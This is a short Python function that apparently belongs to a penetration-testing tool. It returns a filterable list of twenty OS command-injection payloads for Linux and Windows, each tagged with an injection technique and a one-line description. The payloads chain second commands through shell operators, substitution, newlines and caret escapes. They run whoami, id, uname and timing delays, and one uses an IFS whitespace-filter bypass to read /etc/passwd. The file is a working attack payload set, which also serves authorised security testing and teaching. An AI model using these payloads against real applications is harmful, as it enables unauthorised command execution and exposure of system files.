def generate_payloads(filters=None):
    all_payloads = [
        {
            "type": "Command Injection -- AND Operator",
            "payload": "&& whoami",
            "description": "Executes the second command only if the first command succeeds.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- OR Operator",
            "payload": "|| whoami",
            "description": "Executes the second command if the first command fails.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Semi-Colon Terminator",
            "payload": "; whoami",
            "description": "Separates commands allowing independent execution.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Pipe Operator",
            "payload": "| whoami",
            "description": "Pipes output of the first command into the second command.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Backticks",
            "payload": "`whoami`",
            "description": "Executes command substitution within backticks.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Subshell Syntax",
            "payload": "$(whoami)",
            "description": "Executes command inside a subshell context.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Newline Injection",
            "payload": "\nwhoami",
            "description": "Injects a newline to terminate the previous command.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Background Execution",
            "payload": "& whoami &",
            "description": "Executes command in background.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Chained Multiple Commands",
            "payload": "&& id && uname -a",
            "description": "Chains multiple commands sequentially.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- IFS Bypass",
            "payload": "cat${IFS}/etc/passwd",
            "description": "Uses Internal Field Separator to bypass whitespace filters.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- AND Operator",
            "payload": "& whoami",
            "description": "Chains command execution in Windows environments.",
            "platform": "windows"
        },
        {
            "type": "Command Injection -- OR Operator",
            "payload": "|| whoami",
            "description": "Executes command when the first command fails.",
            "platform": "windows"
        },
        {
            "type": "Command Injection -- Command Separator",
            "payload": "&& dir",
            "description": "Executes directory listing after first command succeeds.",
            "platform": "windows"
        },
        {
            "type": "Command Injection -- Pipe Operator",
            "payload": "| whoami",
            "description": "Passes output of one command into another.",
            "platform": "windows"
        },
        {
            "type": "Command Injection -- Caret Escape",
            "payload": "^& whoami",
            "description": "Uses caret to escape characters in Windows CMD.",
            "platform": "windows"
        },
        {
            "type": "Command Injection -- Parentheses",
            "payload": "& (whoami)",
            "description": "Executes grouped command in Windows shell.",
            "platform": "windows"
        },
        {
            "type": "Command Injection -- Time Delay",
            "payload": "&& sleep 5",
            "description": "Introduces delay in execution for testing timing behavior.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Time Delay",
            "payload": "& timeout 5",
            "description": "Creates delay using Windows timeout command.",
            "platform": "windows"
        },
        {
            "type": "Command Injection -- Environment Variable Access",
            "payload": "&& echo $PATH",
            "description": "Accesses environment variable in Unix-like systems.",
            "platform": "linux"
        },
        {
            "type": "Command Injection -- Environment Variable Access",
            "payload": "& echo %PATH%",
            "description": "Accesses environment variable in Windows systems.",
            "platform": "windows"
        }
    ]
    if not filters: return all_payloads
    else:
        filtered = []
        for p in all_payloads:
            match = True
            if 'type' in filters and filters['type'].lower() not in p['type'].lower(): match = False
            if 'platform' in filters and p.get('platform') != filters['platform']: match = False
            if match: filtered.append(p)
        return filtered
